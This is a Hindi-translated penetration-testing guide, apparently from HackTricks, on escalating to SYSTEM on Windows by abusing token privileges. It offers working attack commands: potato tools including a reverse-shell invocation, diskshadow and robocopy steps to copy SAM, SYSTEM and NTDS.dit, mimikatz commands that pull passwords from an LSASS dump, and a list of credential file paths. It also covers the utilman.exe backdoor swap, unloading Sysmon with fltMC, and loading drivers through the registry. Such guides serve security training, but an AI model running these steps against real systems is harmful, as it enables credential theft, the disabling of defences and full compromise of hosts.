# Abusing Tokens

{{#include ../../banners/hacktricks-training.md}}

## Tokens

अगर आपको **Windows Access Tokens क्या हैं, यह नहीं पता**, तो आगे बढ़ने से पहले यह पेज पढ़ें:


{{#ref}}
access-tokens.md
{{#endref}}

**आपके पास पहले से मौजूद tokens का दुरुपयोग करके privileges escalate करना संभव हो सकता है।**

### SeImpersonatePrivilege

यह privilege किसी process को token impersonate करने की अनुमति देता है (लेकिन token बनाने की नहीं), बशर्ते वह उस token का handle प्राप्त कर सके। Windows service (DCOM) को किसी exploit के विरुद्ध NTLM authentication करने के लिए प्रेरित करके privileged token प्राप्त किया जा सकता है। इससे बाद में SYSTEM privileges के साथ process चलाना संभव होता है।<sup>[[2]](#references)</sup> इस primitive का फायदा [JuicyPotato](https://github.com/ohpe/juicy-potato), [RogueWinRM](https://github.com/antonioCoco/RogueWinRM) (इसके लिए WinRM disabled होना चाहिए), [SweetPotato](https://github.com/CCob/SweetPotato), और [PrintSpoofer](https://github.com/itm4n/PrintSpoofer) जैसे tools से उठाया जा सकता है।

Loopback-only web application से coercion का एक अलग संभावित रास्ता मिल सकता है, अगर कोई local user ऐसे authenticated endpoint तक पहुँच सके जो अधिक privileged identity के तहत caller द्वारा चुने गए URL पर request भेजता हो। Endpoint के authorization और URL restrictions, outbound client की वास्तविक identity और authentication behavior, तथा यह जाँचें कि क्या वह client कम privileged user के नियंत्रण वाले listener तक पहुँच सकता है। केवल `SeImpersonatePrivilege` enabled होना, IIS listener होना, या URL-fetch parameter होना किसी privileged token या escalation path को साबित नहीं करता। यह जाँच passive रखें; enumeration के दौरान coercion requests न भेजें। Microsoft के [client impersonation](https://learn.microsoft.com/en-us/windows/win32/secauthz/client-impersonation) और [IIS application-pool identity](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities) दस्तावेज़ देखें।

आधुनिक operator notes:

- **JuicyPotato पुराना है**: Windows 10 1809+/Server 2019+ पर, इस आधार पर **GodPotato**, **SigmaPotato**, **PrintNotifyPotato**, **RoguePotato**, **SharpEfsPotato/EfsPotato**, या **PrintSpoofer** को प्राथमिकता दें कि कौन-सा RPC/COM surface अब भी पहुँच योग्य है।
- अगर आपने **`LOCAL SERVICE`** या **`NETWORK SERVICE`** के रूप में चल रही service को compromise किया है और `whoami /priv` में **filtered token** दिखता है, जिसमें `SeImpersonatePrivilege`/`SeAssignPrimaryTokenPrivilege` नहीं हैं, तो पहले उस account का **default privilege set** वापस प्राप्त करें (उदाहरण के लिए **FullPowers** से), फिर potato family के tools दोबारा आज़माएँ।<sup>[[3]](#references)</sup>
- कुछ नए forks मूल tools की तुलना में operators के लिए अधिक सुविधाजनक हैं। उदाहरण के लिए, **SigmaPotato** reflection/in-memory execution और आधुनिक Windows compatibility जोड़ता है, जबकि **PrintNotifyPotato** PrintNotify COM service का दुरुपयोग करता है और classic Spooler path disabled होने पर अक्सर उपयोगी होता है।

```cmd
FullPowers.exe -c "cmd /c whoami /priv" -z
GodPotato.exe -cmd "cmd /c whoami"
SigmaPotato.exe --revshell <ip> <port>
PrintNotifyPotato.exe whoami
```


{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}


{{#ref}}
juicypotato.md
{{#endref}}

### SeAssignPrimaryPrivilege

यह **SeImpersonatePrivilege** से बहुत मिलता-जुलता है; विशेषाधिकार प्राप्त token पाने के लिए यह **वही तरीका** इस्तेमाल करता है।\
इसके बाद, यह विशेषाधिकार किसी नए/निलंबित process को **primary token असाइन करने** की अनुमति देता है। विशेषाधिकार प्राप्त impersonation token से आप एक primary token प्राप्त कर सकते हैं (DuplicateTokenEx)।\
इस token से, आप 'CreateProcessAsUser' का उपयोग करके **नया process** बना सकते हैं, या एक process को suspended बनाकर **token सेट** कर सकते हैं (आम तौर पर, किसी चल रहे process का primary token संशोधित नहीं किया जा सकता)।<sup>[[2]](#references)</sup>

### SeTcbPrivilege

अगर आपने यह token सक्षम किया है, तो आप credentials जाने बिना किसी भी अन्य user के लिए **impersonation token** पाने के लिए **KERB_S4U_LOGON** का उपयोग कर सकते हैं, token में **कोई भी group** (admins) जोड़ सकते हैं, token का **integrity level** "**medium**" पर सेट कर सकते हैं, और यह token **मौजूदा thread** को असाइन कर सकते हैं (SetThreadToken)।<sup>[[2]](#references)</sup>

### SeBackupPrivilege

यह विशेषाधिकार सिस्टम को किसी भी file पर सभी read access **देने** के लिए बाध्य करता है (केवल read operations तक सीमित)। इसका उपयोग registry से स्थानीय Administrator accounts के **password hashes पढ़ने** के लिए किया जाता है। इसके बाद, hash के साथ "**psexec**" या "**wmiexec**" जैसे tools इस्तेमाल किए जा सकते हैं (Pass-the-Hash technique)। हालांकि, यह technique दो स्थितियों में काम नहीं करती: जब Local Administrator account disabled हो, या जब कोई policy दूरस्थ रूप से कनेक्ट होने वाले Local Administrators के administrative rights हटा देती हो।<sup>[[2]](#references)</sup>\
व्यवहार में, सबसे विश्वसनीय built-in workflow आम तौर पर **VSS + `robocopy /b`** होता है: shadow copy बनाएं/उपलब्ध कराएं, फिर **backup mode** में `SAM`/`SYSTEM` या `NTDS.dit` कॉपी करें, जिससे file ACLs बायपास हो जाते हैं।<sup>[[4]](#references)</sup>

```cmd
:: shadow.txt
set context persistent nowriters
add volume c: alias tk
create
expose %tk% z:

:: then copy sensitive files from the snapshot
diskshadow /s shadow.txt
robocopy /b z:\Windows\System32\Config C:\temp SAM SYSTEM SECURITY
robocopy /b z:\Windows\NTDS C:\temp ntds.dit
```

आप इस **privilege का दुरुपयोग** इन तरीकों से कर सकते हैं:

- [https://github.com/Hackplayers/PsCabesha-tools/blob/master/Privesc/Acl-FullControl.ps1](https://github.com/Hackplayers/PsCabesha-tools/blob/master/Privesc/Acl-FullControl.ps1)
- [https://github.com/giuliano108/SeBackupPrivilege/tree/master/SeBackupPrivilegeCmdLets/bin/Debug](https://github.com/giuliano108/SeBackupPrivilege/tree/master/SeBackupPrivilegeCmdLets/bin/Debug)
- [https://www.youtube.com/watch?v=IfCysW0Od8w\&t=2610\&ab_channel=IppSec](https://www.youtube.com/watch?v=IfCysW0Od8w&t=2610&ab_channel=IppSec) में **IppSec** को फ़ॉलो करके
- या इस section में बताए अनुसार:


{{#ref}}
../active-directory-methodology/privileged-groups-and-token-privileges.md
{{#endref}}

### SeRestorePrivilege

यह privilege किसी भी system file पर **write access** देता है, चाहे उस file की Access Control List (ACL) कुछ भी हो। इससे privilege escalation के कई रास्ते खुलते हैं, जिनमें **services को modify करना**, DLL Hijacking करना और Image File Execution Options के ज़रिए **debuggers** सेट करना शामिल है।<sup>[[2]](#references)</sup>

### SeCreateTokenPrivilege

SeCreateTokenPrivilege एक शक्तिशाली permission है, जो खास तौर पर तब उपयोगी होती है जब किसी user के पास tokens को impersonate करने की क्षमता हो, लेकिन SeImpersonatePrivilege न हो। यह क्षमता ऐसे token को impersonate करने पर निर्भर करती है जो उसी user का प्रतिनिधित्व करता हो और जिसका integrity level मौजूदा process के integrity level से अधिक न हो।<sup>[[2]](#references)</sup>

**मुख्य बातें:**

- **SeImpersonatePrivilege के बिना Impersonation:** कुछ खास शर्तों के तहत tokens को impersonate करके EoP के लिए SeCreateTokenPrivilege का उपयोग किया जा सकता है।
- **Token Impersonation की शर्तें:** सफल impersonation के लिए target token उसी user का होना चाहिए और उसका integrity level, impersonation करने वाले process के integrity level से कम या बराबर होना चाहिए।
- **Impersonation Tokens बनाना और Modify करना:** Users एक impersonation token बना सकते हैं और उसमें किसी privileged group का SID (Security Identifier) जोड़कर उसे बेहतर बना सकते हैं।

### SeLoadDriverPrivilege

यह privilege किसी process को `ImagePath` और `Type` की खास values वाली registry entry बनाकर **device drivers load और unload** करने देता है। चूँकि `HKLM` (HKEY_LOCAL_MACHINE) पर सीधे write access प्रतिबंधित है, इसलिए इसके बजाय `HKCU` (HKEY_CURRENT_USER) का उपयोग किया जा सकता है। हालाँकि, `HKCU` entry को kernel द्वारा driver configuration के रूप में पहचाने जाने के लिए एक खास path आवश्यक है।<sup>[[2]](#references)</sup>

आधुनिक offensive उपयोग में आम तौर पर **BYOVD** (अपना vulnerable driver लाएँ) शामिल है: एक **signed लेकिन vulnerable** kernel driver load करें और फिर उसके IOCTLs का उपयोग protections को disable करने या kernel code execution तक पहुँचने के लिए करें। ध्यान रखें कि हाल के Windows 11/Server builds पर **Microsoft vulnerable driver blocklist** और/या **HVCI/Memory Integrity** अक्सर पुराने public chains को काम नहीं करने देते। इसलिए, `szkg64.sys` जैसे classic उदाहरण अब हर स्थिति में भरोसेमंद नहीं हैं।

यह path `\Registry\User\<RID>\System\CurrentControlSet\Services\DriverName` है, जहाँ `<RID>` मौजूदा user का Relative Identifier है। `HKCU` के भीतर यह पूरा path बनाना होगा और दो values सेट करनी होंगी:<sup>[[2]](#references)</sup>

- `ImagePath`, जो execute की जाने वाली binary का path है
- `Type`, जिसकी value `SERVICE_KERNEL_DRIVER` (`0x00000001`) होनी चाहिए।

**अनुसरण करने के चरण:**

1. Write access प्रतिबंधित होने के कारण `HKLM` के बजाय `HKCU` का उपयोग करें।
2. `HKCU` में path `\Registry\User\<RID>\System\CurrentControlSet\Services\DriverName` बनाएँ, जहाँ `<RID>` मौजूदा user का Relative Identifier है।
3. `ImagePath` को binary के execution path पर सेट करें।
4. `Type` को `SERVICE_KERNEL_DRIVER` (`0x00000001`) पर सेट करें।

```python
# Example Python code to set the registry values
import winreg as reg

# Define the path and values
path = r'Software\YourPath\System\CurrentControlSet\Services\DriverName' # Adjust 'YourPath' as needed
key = reg.OpenKey(reg.HKEY_CURRENT_USER, path, 0, reg.KEY_WRITE)
reg.SetValueEx(key, "ImagePath", 0, reg.REG_SZ, "path_to_binary")
reg.SetValueEx(key, "Type", 0, reg.REG_DWORD, 0x00000001)
reg.CloseKey(key)
```

इस privilege का abuse करने के और तरीके यहां दिए गए हैं: [https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges#seloaddriverprivilege](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges#seloaddriverprivilege)

### SeTakeOwnershipPrivilege

यह **SeRestorePrivilege** के समान है। इसका मुख्य कार्य किसी process को **किसी object का ownership लेने** की अनुमति देना है, जिससे WRITE_OWNER access rights देकर explicit discretionary access की आवश्यकता को दरकिनार किया जा सकता है। इस प्रक्रिया में पहले लिखने के उद्देश्य से इच्छित registry key का ownership सुरक्षित करना, फिर write operations सक्षम करने के लिए DACL में बदलाव करना शामिल है।<sup>[[2]](#references)</sup>

```bash
takeown /f 'C:\some\file.txt' #Now the file is owned by you
icacls 'C:\some\file.txt' /grant <your_username>:F #Now you have full access
# Use this with files that might contain credentials such as
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software
%WINDIR%\repair\security
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
c:\inetpub\wwwwroot\web.config
```

### SeDebugPrivilege

यह privilege **अन्य processes को debug करने** की अनुमति देता है, जिसमें memory को read और write करना भी शामिल है। इस privilege के साथ memory injection की कई strategies अपनाई जा सकती हैं, जो अधिकांश antivirus और host intrusion prevention solutions से बचने में सक्षम हैं।<sup>[[2]](#references)</sup>

आधुनिक Windows में याद रखें कि `SeDebugPrivilege` आम तौर पर **non-protected SYSTEM processes** को खोलने और उनके tokens duplicate करने के लिए पर्याप्त है, लेकिन यह इस बात की **गारंटी नहीं** देता कि आप **LSASS** को access कर सकते हैं। अगर **RunAsPPL / LSA Protection** enabled है, तो `SeDebugPrivilege` मौजूद होने पर भी non-protected processes, LSASS को read या inject नहीं कर सकते। ऐसे में किसी दूसरे non-PPL SYSTEM process से token चुराएँ, या यह मानने के बजाय कि `procdump` काम करेगा, PPL bypass/BYOVD के साथ chain करें। `SeDebugPrivilege` + `SeImpersonatePrivilege` का इस्तेमाल करके token copy करने के पूरे उदाहरण के लिए [यह पेज](sedebug-+-seimpersonate-copy-token.md) देखें।

#### मेमोरी डंप करें

आप process की **memory capture** करने के लिए [SysInternals Suite](https://docs.microsoft.com/en-us/sysinternals/downloads/sysinternals-suite) से [ProcDump](https://docs.microsoft.com/en-us/sysinternals/downloads/procdump) का इस्तेमाल कर सकते हैं। विशेष रूप से, यह **Local Security Authority Subsystem Service (**[**LSASS**](https://en.wikipedia.org/wiki/Local_Security_Authority_Subsystem_Service)**)** process पर लागू हो सकता है, जो किसी user के system में सफलतापूर्वक log in करने के बाद उसके credentials को store करने के लिए ज़िम्मेदार है।

फिर passwords पाने के लिए आप इस dump को mimikatz में load कर सकते हैं:

```
mimikatz.exe
mimikatz # log
mimikatz # sekurlsa::minidump lsass.dmp
mimikatz # sekurlsa::logonpasswords
```

पहले से सेव किया गया, पढ़ने योग्य LSASS dump उपलब्ध हो सकता है, भले ही मौजूदा account के पास live protected process को capture करने की अनुमति न हो। किसी dump file या इसी तरह नामित archive को केवल एक सुराग मानें: access और contents की पुष्टि करें, फिर आकलन करें कि उससे मिली कोई credential अब भी valid है या नहीं और क्या वह अधिक privilege वाला context प्रदान करती है। केवल file names से यह साबित नहीं होता कि किसी archive में dump है या credentials दोबारा इस्तेमाल किए जा सकते हैं।

#### RCE

अगर आपको `NT SYSTEM` shell चाहिए, तो आप इसका उपयोग कर सकते हैं:

- [**SeDebugPrivilege-Exploit (C++)**](https://github.com/bruno-1337/SeDebugPrivilege-Exploit)
- [**SeDebugPrivilegePoC (C#)**](https://github.com/daem0nc0re/PrivFu/tree/main/PrivilegedOperations/SeDebugPrivilegePoC)
- [**psgetsys.ps1 (Powershell Script)**](https://raw.githubusercontent.com/decoder-it/psgetsystem/master/psgetsys.ps1)

```bash
# Get the PID of a process running as NT SYSTEM
import-module psgetsys.ps1; [MyProcess]::CreateProcessFromParent(<system_pid>,<command_to_execute>)
```

### SeManageVolumePrivilege

यह अधिकार (volume maintenance tasks करना) privileged volume operations में सहायता कर सकता है, लेकिन यह अपने आप readable raw-volume handle या मनमानी file access की गारंटी नहीं देता। Device ACLs, token state, Windows version और अनुरोधित operation अब भी मायने रखते हैं। अनुमत volume-control operation इसके बजाय filesystem ACLs बदल सकता है; यह एक mutating और संभावित रूप से पूरे volume को प्रभावित करने वाली कार्रवाई है। CA host पर certificate abuse के लिए usable private-key material तक access भी आवश्यक है, और EFS-protected files के लिए अब भी authorized decryption या recovery key चाहिए। विस्तृत prerequisites नीचे देखें।<sup>[[5]](#references)</sup>

विस्तृत techniques और mitigations देखें:

{{#ref}}
semanagevolume-perform-volume-maintenance-tasks.md
{{#endref}}

## Privileges जाँचें

```
whoami /priv
```

**Disabled** के रूप में दिखाई देने वाले **tokens** को आमतौर पर सक्षम किया जा सकता है, इसलिए आप अक्सर _Enabled_ और _Disabled_ दोनों privileges का दुरुपयोग कर सकते हैं।

### सभी tokens सक्षम करें

यदि आपके पास disabled privileges हैं, तो आप सभी tokens सक्षम करने के लिए script [**EnableAllTokenPrivs.ps1**](https://raw.githubusercontent.com/fashionproof/EnableAllTokenPrivs/master/EnableAllTokenPrivs.ps1) का उपयोग कर सकते हैं:

```bash
.\EnableAllTokenPrivs.ps1
whoami /priv
```

या इस [**post**](https://www.leeholmes.com/adjusting-token-privileges-in-powershell/) में एम्बेड किया गया **script**।

## तालिका

सभी token privileges की cheatsheet [https://github.com/gtworek/Priv2Admin](https://github.com/gtworek/Priv2Admin) पर है। नीचे दिए गए सारांश में केवल वे सीधे तरीके शामिल हैं जिनसे privilege का दुरुपयोग करके admin session प्राप्त किया जा सकता है या संवेदनशील फ़ाइलें पढ़ी जा सकती हैं।<sup>[[1]](#references)</sup>

| Privilege                  | Impact      | Tool                    | Execution path                                                                                                                                                                                                                                                                                                                                     | Remarks                                                                                                                                                                                                                                                                                                                        |
| -------------------------- | ----------- | ----------------------- | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ |
| **`SeAssignPrimaryToken`** | _**Admin**_ | 3rd party tool          | _"इससे उपयोगकर्ता tokens का impersonate करके potato.exe, rottenpotato.exe और juicypotato.exe जैसे tools का उपयोग करके nt system तक privesc कर सकता है"_                                                                                                                                                                                                      | इस अपडेट के लिए [Aurélien Chalot](https://twitter.com/Defte_) का धन्यवाद। जल्द ही इसे किसी recipe की तरह और स्पष्ट रूप में लिखने की कोशिश करूँगा।                                                                                                                                                                                         |
| **`SeBackup`**             | **खतरा**  | _**Built-in commands**_ | `robocopy /b` या SeBackup-aware copy helpers का उपयोग करके संवेदनशील फ़ाइलें पढ़ें।                                                                                                                                                                                                                                                                 | <p>- `SAM`/`SYSTEM`, `SECURITY`, `NTDS.dit`, और कभी-कभी `%WINDIR%\MEMORY.DMP` के लिए उपयोगी।<br><br>- `robocopy` सुविधाजनक है, लेकिन locked/open files के लिए dedicated SeBackup cmdlets/APIs अक्सर अधिक लचीले होते हैं।</p>                                                                                                   |
| **`SeCreateToken`**        | _**Admin**_ | 3rd party tool          | `NtCreateToken` का उपयोग करके local admin rights सहित मनमाना token बनाएँ।                                                                                                                                                                                                                                                                          |                                                                                                                                                                                                                                                                                                                                |
| **`SeDebug`**              | _**Admin**_ | **PowerShell**          | किसी **non-PPL** SYSTEM token को duplicate करें या किसी non-protected process से memory dump करें।                                                                                                                                                                                                                                                                 | <p>यदि RunAsPPL/LSA Protection सक्षम है, तो LSASS dumping आमतौर पर block हो जाती है।</p><p>Script यहाँ उपलब्ध है: [FuzzySecurity](https://github.com/FuzzySecurity/PowerShell-Suite/blob/master/Conjure-LSASS.ps1)</p>                                                                                                               |
| **`SeImpersonate`**        | _**Admin**_ | 3rd party tool          | SYSTEM spawn करने के लिए **Potato family** / named-pipe impersonation का उपयोग करें (`PrintSpoofer`, `RoguePotato`, `GodPotato`, `SigmaPotato`, `PrintNotifyPotato` आदि)।                                                                                                                                                                                    | <p>यह IIS APPPOOL, MSSQL, scheduled tasks जैसे service accounts से, या ऐसे किसी भी context से सबसे व्यावहारिक है जिसके पास पहले से `SeImpersonatePrivilege` हो।</p>                                                                                                                                                                            |
| **`SeLoadDriver`**         | _**Admin**_ | 3rd party tool          | <p>1. हस्ताक्षरित, लेकिन vulnerable kernel driver (BYOVD) लोड करें<br>2. Kernel R/W प्राप्त करने, security tooling disable करने या SYSTEM तक elevate करने के लिए driver के IOCTLs का उपयोग करें<br><br>वैकल्पिक रूप से, इस privilege का उपयोग builtin command <code>fltMC</code> से security-संबंधित drivers unload करने के लिए किया जा सकता है, जैसे <code>fltMC sysmondrv</code></p>                     | <p><code>szkg64.sys</code> जैसे पुराने public drivers को modern Windows पर vulnerable-driver blocklist / HVCI द्वारा अधिकाधिक block किया जा रहा है।</p>                                                                                                                                                                               |
| **`SeRestore`**            | _**Admin**_ | **PowerShell**          | <p>1. SeRestore privilege उपलब्ध होने पर PowerShell/ISE लॉन्च करें।<br>2. <a href="https://github.com/gtworek/PSBits/blob/master/Misc/EnableSeRestorePrivilege.ps1">Enable-SeRestorePrivilege</a>) से privilege enable करें।<br>3. utilman.exe का नाम बदलकर utilman.old करें<br>4. cmd.exe का नाम बदलकर utilman.exe करें<br>5. Console lock करें और Win+U दबाएँ</p> | <p>कुछ AV software इस attack का पता लगा सकते हैं।</p><p>वैकल्पिक तरीके में इसी privilege का उपयोग करके "Program Files" में रखे service binaries को replace किया जाता है।</p>                                                                                                                                                            |
| **`SeTakeOwnership`**      | _**Admin**_ | _**Built-in commands**_ | <p>1. <code>takeown.exe /f "%windir%\system32"</code><br>2. <code>icacls.exe "%windir%\system32" /grant "%username%":F</code><br>3. cmd.exe का नाम बदलकर utilman.exe करें<br>4. Console lock करें और Win+U दबाएँ</p>                                                                                                                                       | <p>कुछ AV software इस attack का पता लगा सकते हैं।</p><p>वैकल्पिक तरीके में इसी privilege का उपयोग करके "Program Files" में रखे service binaries को replace किया जाता है।</p>                                                                                                                                                           |
| **`SeTcb`**                | _**Admin**_ | 3rd party tool          | <p>Tokens में बदलाव करके उनमें local admin rights शामिल करें। इसके लिए SeImpersonate की आवश्यकता हो सकती है।</p><p>सत्यापन होना बाकी है।</p>                                                                                                                                                                                                                                     |                                                                                                                                                                                                                                                                                                                                |

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [gtworek/Priv2Admin - Windows privileges से admin तक के exploitation paths](https://github.com/gtworek/Priv2Admin)
- [2] [LPE के लिए Token Privileges का दुरुपयोग](https://github.com/hatRiot/token-priv/blob/master/abusing_token_eop_1.0.txt)
- [3] [itm4n – मेरी Privileges वापस दिलाओ! कृपया?](https://itm4n.github.io/localservice-privileges/)
- [4] [Microsoft – Robocopy (`/b` backup mode से file/folder ACL checks bypass होते हैं)](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/robocopy)
- [5] [Microsoft – Volume maintenance tasks करना (SeManageVolumePrivilege)](https://learn.microsoft.com/previous-versions/windows/it-pro/windows-10/security/threat-protection/security-policy-settings/perform-volume-maintenance-tasks)
- [6] [0xdf – HTB: Certificate (SeManageVolumePrivilege → CA key exfil → Golden Certificate)](https://0xdf.gitlab.io/2025/10/04/htb-certificate.html)

{{#include ../../banners/hacktricks-training.md}}
